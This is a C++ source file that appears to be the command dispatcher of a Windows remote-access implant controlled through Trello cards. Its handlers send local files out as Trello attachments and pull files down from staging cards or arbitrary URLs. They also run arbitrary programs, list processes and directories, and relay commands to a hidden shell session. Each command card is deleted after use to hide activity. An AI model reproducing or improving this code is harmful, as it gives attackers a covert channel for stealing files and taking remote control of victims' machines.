#include "commands.h"
#include "terminal.h"
#include "runtime.h"

#include "config.h"
#include "../common/http_utils.h"
#include "../common/trello_api.h"
#include "../common/file_transfer.h"
// #include "tools/debug.h"

#include <windows.h>
#include <winhttp.h>
#include <filesystem>
#include <sstream>
#include <iomanip>
#include <tlhelp32.h>
#include <vector>
#include <string>

namespace fs = std::filesystem;

static void HandleDownload(const std::string& filePath, const std::string& resListId) {
    std::string command = "download " + filePath;
    std::string cardId = CreateTrelloCard(resListId, command);
    if (cardId.empty()) {
        PostResults(command, "Failed to create result card for download.", resListId);
        return;
    }

    std::string attachUrl;
    std::string error;
    if (!UploadFileToTrello(filePath, cardId, attachUrl, error)) {
        PostResults(command, error, resListId);
        HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + cardId).c_str());
        return;
    }

    // DbgLog("commands", ("File sync complete. Card ID: " + cardId).c_str());
}

static void HandleUpload(const std::string& stagingCardId, const std::string& resListId) {
    std::string command = "upload " + stagingCardId;
    std::string trimmedId = stagingCardId;
    size_t first = trimmedId.find_first_not_of(" \t\r\n");
    size_t last = trimmedId.find_last_not_of(" \t\r\n");
    if (first == std::string::npos) {
        PostResults(command, "Empty staging card id.", resListId);
        return;
    }
    trimmedId = trimmedId.substr(first, last - first + 1);

    std::string originalName;
    if (!GetManifestOriginalName(trimmedId, originalName)) {
        PostResults(command, "Failed to read file manifest from staging card.", resListId);
        return;
    }

    char cwd[MAX_PATH];
    DWORD cwdLen = GetCurrentDirectoryA(MAX_PATH, cwd);
    if (cwdLen == 0 || cwdLen >= MAX_PATH) {
        PostResults(command, "Failed to get current working directory.", resListId);
        return;
    }

    std::string localPath = std::string(cwd) + "\\" + originalName;
    std::string error;
    if (!DownloadCardFile(trimmedId, localPath, error)) {
        PostResults(command, "Download to device failed: " + error, resListId);
        return;
    }

    PostResults(command, "Saved: " + localPath, resListId);
    // DbgLog("commands", ("Inbound file saved: " + localPath).c_str());
}

static void HandleDir(const std::string& dir, const std::string& resListId) {
    std::ostringstream output;

    try {
        fs::path cwd = fs::current_path();
        output << "Current working directory: " << cwd << "\n\nContents:\n";

        for (const auto& entry : fs::directory_iterator(cwd)) {
            std::string type = entry.is_directory() ? "[DIR] " : "[FILE] ";
            output << type << entry.path().filename().string() << '\n';
        }
    } catch (const fs::filesystem_error& e) {
        output << "Error: " << e.what() << '\n';
    }

    PostResults("dir " + dir, output.str(), resListId);
}

static void HandleCd(const std::string& dir, const std::string& resListId) {
    std::error_code ec;
    fs::current_path(dir, ec);

    if (ec) {
        PostResults("cd " + dir, "Error: " + ec.message(), resListId);
        return;
    }
    std::string results = "Changed directory to: " + fs::current_path().string();
    PostResults("cd " + dir, results, resListId);
}

static void HandleTaskList(const std::string& resListId) {
    std::ostringstream output;

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        PostResults("tasklist", "Error: Unable to create process snapshot.", resListId);
        return;
    }

    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (!Process32First(hSnapshot, &pe32)) {
        CloseHandle(hSnapshot);
        PostResults("tasklist", "Error: Unable to retrieve process information.", resListId);
        return;
    }

    output << std::left << std::setw(35) << "Image Name"
           << std::right << std::setw(10) << "PID" << '\n';
    output << std::string(47, '=') << '\n';

    do {
        #ifdef UNICODE
        std::wstring wName(pe32.szExeFile);
        std::string exeName(wName.begin(), wName.end());
        #else
        std::string exeName = pe32.szExeFile;
        #endif

        output << std::left << std::setw(35) << exeName
               << std::right << std::setw(10) << pe32.th32ProcessID << '\n';

    } while (Process32Next(hSnapshot, &pe32));

    CloseHandle(hSnapshot);
    PostResults("tasklist", output.str(), resListId);
}

static void HandleCopy(const std::string& source, const std::string& destination, const std::string& resListId) {
    fs::path sourcePath(source);
    fs::path destinationPath(destination);
    std::error_code ec;

    if (!fs::exists(sourcePath, ec)) {
        PostResults("copy " + source + " " + destination,
                    "The system cannot find the file specified.", resListId);
        return;
    }

    if (fs::is_directory(destinationPath, ec)) {
        destinationPath /= sourcePath.filename();
    }

    fs::copy_file(sourcePath, destinationPath, fs::copy_options::overwrite_existing, ec);
    if (ec) {
        PostResults("copy " + source + " " + destination, "Copy error: " + ec.message(), resListId);
        return;
    }

    PostResults("copy " + source + " " + destination, "\t1 file(s) copied.", resListId);
}

static void HandleExecute(const std::string& command, const std::string& resListId) {
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

    std::string cmd_buffer = command;

    BOOL success = CreateProcessA(
        NULL,
        &cmd_buffer[0],
        NULL,
        NULL,
        FALSE,
        0,
        NULL,
        NULL,
        &si,
        &pi
    );

    if (!success) {
        PostResults(command, "Failed to execute. Windows Error Code: " + std::to_string(GetLastError()), resListId);
        return;
    }

    PostResults(command, "Process started successfully (PID: " + std::to_string(pi.dwProcessId) + ").", resListId);
}

static void HandleDownloadFileWinHttp(const std::string& url_str, const std::string& save_path, const std::string& resListId) {
    std::error_code ec;
    fs::create_directories(fs::path(save_path).parent_path(), ec);

    std::wstring wurl(url_str.begin(), url_str.end());

    URL_COMPONENTS urlComp = {0};
    urlComp.dwStructSize = sizeof(URL_COMPONENTS);
    urlComp.dwHostNameLength = (DWORD)-1;
    urlComp.dwUrlPathLength = (DWORD)-1;
    urlComp.dwExtraInfoLength = (DWORD)-1;

    if (!WinHttpCrackUrl(wurl.c_str(), 0, 0, &urlComp)) {
        PostResults("download_file_winhttp " + url_str + " " + save_path, "Failed to crack URL.", resListId);
        return;
    }

    std::wstring host(urlComp.lpszHostName, urlComp.dwHostNameLength);
    std::wstring path(urlComp.lpszUrlPath, urlComp.dwUrlPathLength);
    if (urlComp.dwExtraInfoLength > 0) {
        path.append(urlComp.lpszExtraInfo, urlComp.dwExtraInfoLength);
    }
    bool is_https = (urlComp.nScheme == INTERNET_SCHEME_HTTPS);

    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) {
        PostResults("download_file_winhttp " + url_str + " " + save_path, "Failed to open session.", resListId);
        return;
    }

    HINTERNET hConnect = WinHttpConnect(hSession, host.c_str(), urlComp.nPort, 0);
    if (!hConnect) {
        WinHttpCloseHandle(hSession);
        PostResults("download_file_winhttp " + url_str + " " + save_path, "Failed to open request.", resListId);
        return;
    }

    DWORD flags = is_https ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", path.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) {
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        PostResults("download_file_winhttp " + url_str + " " + save_path, "Failed to open request.", resListId);
        return;
    }

    BOOL bResults = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    if (bResults) bResults = WinHttpReceiveResponse(hRequest, NULL);

    if (bResults) {
        HANDLE hFile = CreateFileA(save_path.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE) {
            DWORD dwSize = 0, dwDownloaded = 0;
            std::vector<char> buffer;

            do {
                dwSize = 0;
                if (!WinHttpQueryDataAvailable(hRequest, &dwSize) || dwSize == 0) break;

                buffer.resize(dwSize);
                if (WinHttpReadData(hRequest, buffer.data(), dwSize, &dwDownloaded)) {
                    DWORD dwWritten = 0;
                    WriteFile(hFile, buffer.data(), dwDownloaded, &dwWritten, NULL);
                }
            } while (dwSize > 0);

            CloseHandle(hFile);
        } else {
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            PostResults("download_file_winhttp " + url_str + " " + save_path, "Failed to create file.", resListId);
            return;
        }
    }

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    PostResults("download_file_winhttp " + url_str + " " + save_path, "File downloaded successfully.", resListId);
}

void HandleCommand(const std::string& command, const std::string& cmdId, const std::string& resListId) {
    if (command.rfind("!set_poll ", 0) == 0) {
        try {
            int secs = std::stoi(command.substr(10));
            if (secs < 1) secs = 1;
            g_commandPollIntervalSecs = secs;
            PostResults(command, "Command poll interval set to " + std::to_string(secs) + " seconds.", resListId);
        } catch (...) {
            PostResults(command, "Invalid interval. Use: !set_poll <seconds>", resListId);
        }
        DeleteCommandCard(cmdId);
    }
    else if (command == "!session_start") {
        if (!g_sessionActive) {
            if (StartSession())
                PostResults("!session_start", "Session started.", resListId);
            else
                PostResults("!session_start", "Failed to start session.", resListId);
        } else {
            PostResults("!session_start", "Session already active.", resListId);
        }
        DeleteCommandCard(cmdId);
    }
    else if (command == "!session_stop") {
        if (g_sessionActive) {
            StopSession();
            PostResults("!session_stop", "Session stopped.", resListId);
        } else {
            PostResults("!session_stop", "No active session.", resListId);
        }
        DeleteCommandCard(cmdId);
    }
    else if (command.rfind("download ", 0) == 0) {
        HandleDownload(command.substr(9), resListId);
        DeleteCommandCard(cmdId);
    }
    else if (command.rfind("upload ", 0) == 0) {
        HandleUpload(command.substr(7), resListId);
        DeleteCommandCard(cmdId);
    }
    else if (command.rfind("dir", 0) == 0) {
        HandleDir(command.substr(3), resListId);
        DeleteCommandCard(cmdId);
    }
    else if (command.rfind("cd", 0) == 0) {
        HandleCd(command.substr(3), resListId);
        DeleteCommandCard(cmdId);
    }
    else if (command.rfind("tasklist", 0) == 0) {
        HandleTaskList(resListId);
        DeleteCommandCard(cmdId);
    }
    else if (command.rfind("copy ", 0) == 0) {
        std::string args = command.substr(5);
        size_t first = args.find_first_not_of(" \t");
        size_t last  = args.find_last_not_of(" \t");
        if (first == std::string::npos) {
            PostResults(command, "Usage: copy <source> <destination>", resListId);
        } else {
            args = args.substr(first, last - first + 1);
            size_t split = args.find(' ');
            if (split == std::string::npos) {
                PostResults(command, "Usage: copy <source> <destination>", resListId);
            } else {
                std::string source = args.substr(0, split);
                std::string dest   = args.substr(split + 1);
                size_t dFirst = dest.find_first_not_of(" \t");
                if (dFirst == std::string::npos) {
                    PostResults(command, "Usage: copy <source> <destination>", resListId);
                } else {
                    dest = dest.substr(dFirst);
                    HandleCopy(source, dest, resListId);
                }
            }
        }
        DeleteCommandCard(cmdId);
    }
    else if (command.rfind("execute ", 0) == 0) {
        HandleExecute(command.substr(8), resListId);
        DeleteCommandCard(cmdId);
    }
    else if (command.rfind("download_file_winhttp ", 0) == 0) {
        std::string args = command.substr(21);

        size_t first = args.find_first_not_of(" \t");
        size_t last  = args.find_last_not_of(" \t");
        if (first == std::string::npos) {
            PostResults(command, "Usage: download_file_winhttp <url> <save_path>", resListId);
        } else {
            args = args.substr(first, last - first + 1);

            size_t split = args.find(' ');
            if (split == std::string::npos) {
                PostResults(command, "Usage: download_file_winhttp <url> <save_path>", resListId);
            } else {
                std::string url  = args.substr(0, split);
                std::string path = args.substr(split + 1);

                size_t pathFirst = path.find_first_not_of(" \t");
                if (pathFirst != std::string::npos) {
                    path = path.substr(pathFirst);

                    auto strip_quotes = [](std::string& s) {
                        if (s.size() >= 2 && s.front() == '"' && s.back() == '"') {
                            s = s.substr(1, s.size() - 2);
                        }
                    };
                    strip_quotes(url);
                    strip_quotes(path);

                    HandleDownloadFileWinHttp(url, path, resListId);
                } else {
                    PostResults(command, "Usage: download_file_winhttp <url> <save_path>", resListId);
                }
            }
        }
        DeleteCommandCard(cmdId);
    }
    else if (g_sessionActive) {
        std::string result = FeedCommand(command);
        DWORD exitCode;
        if (!GetExitCodeProcess(g_hShellProcess, &exitCode) || exitCode != STILL_ACTIVE) {
            StopSession();
            result += "\n[Terminal session ended unexpectedly]";
        }
        PostResults(command, result, resListId);
        DeleteCommandCard(cmdId);
    }
}
